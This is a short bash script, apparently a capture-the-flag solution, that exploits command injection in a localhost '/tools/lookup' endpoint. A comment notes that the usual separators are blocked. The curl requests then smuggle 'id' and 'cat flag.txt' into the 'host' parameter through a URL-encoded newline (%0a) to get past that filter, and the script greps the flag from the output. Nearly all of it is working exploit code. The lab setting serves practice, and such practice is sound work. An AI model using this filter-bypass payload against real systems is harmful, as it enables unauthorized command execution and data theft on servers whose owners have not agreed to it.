#!/usr/bin/env bash
# 20 Command injection from a Kali terminal: ; & | ` $ are blocked; a URL-encoded newline (%0a) separates commands.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
U=http://localhost:5000/tools/lookup
curl -s "$U?host=x;id" | head -c 150; echo
curl -s "$U?host=x%0aid" | head -c 200; echo
curl -s "$U?host=x%0acat%20flag.txt" | tee /tmp/wk/w20; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w20 | head -1)"
